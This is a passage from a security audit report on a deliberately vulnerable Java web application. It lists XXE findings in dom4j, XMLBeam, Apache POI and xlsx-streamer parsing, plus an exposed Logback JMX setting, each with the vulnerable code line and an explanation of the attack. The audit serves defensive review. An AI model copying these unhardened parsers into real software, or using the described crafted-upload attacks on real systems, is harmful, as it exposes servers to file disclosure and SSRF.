- **Explanation**: `DocumentHelper.parseText` relies on dom4j’s default XML parsing behavior. In dom4j versions prior to the fix referenced in the comment, external entities are enabled, allowing XXE-based file read, SSRF, or DoS. The code does not apply explicit parser hardening.

### [HIGH] XXE via XMLBeam request body deserialization
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
          HttpEntity<String> post(@RequestBody UserPayload user) {
              try {
                  logger.info(user.toString());
                  return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: This endpoint deserializes XML request bodies using XMLBeam. XMLBeam is vulnerable to XXE in affected versions (CVE-2018-1259). An attacker can define external entities in the XML payload, potentially causing file disclosure, SSRF, or DoS. Resolved entity content may also be reflected through `user.getUserName()`.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java



### [HIGH] XXE in Apache POI OOXML parsing of uploaded file
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and passes it directly to Apache POI's `XSSFWorkbook`. If the application uses a vulnerable `poi-ooxml` version (the code comment identifies XXE in versions <= 3.10 and DoS in versions <= 3.14, with 3.15+ as safe), the underlying XML parser may process external entities or DTDs inside the XLSX package. An attacker can upload a crafted `.xlsx` file to read local files, perform SSRF against internal services, or cause denial of service; file contents may also be reflected through the returned cell values.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java



### HIGH XXE in XLSX parsing via vulnerable xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and passes it directly to `StreamingReader` from the `xlsx-streamer` library. Vulnerable versions of this library parse XML parts of the XLSX file with external entity resolution enabled. An attacker can upload a crafted XLSX file containing a malicious `xl/workbook.xml` with an external entity declaration, enabling XML External Entity (XXE) attacks such as local file disclosure, server-side request forgery, or denial of service.

## src/main/java/org/joychou/security/WebSecurityConfig.java



## src/main/resources/logback-online.xml



### MEDIUM Insecure configuration: Logback JMX remote configuration enabled
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-749
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: This enables Logback’s JMX remote configuration feature. If the application’s JMX endpoint is reachable and insufficiently protected, an attacker can connect to the JMX interface and reconfigure logging at runtime. This may allow changing log levels, adding or modifying appenders, redirecting log output, disabling security-relevant logging, or introducing dangerous Logback features, leading to information disclosure, loss of auditability, denial of service, or further exploitation depending on the available Logback configuration options.
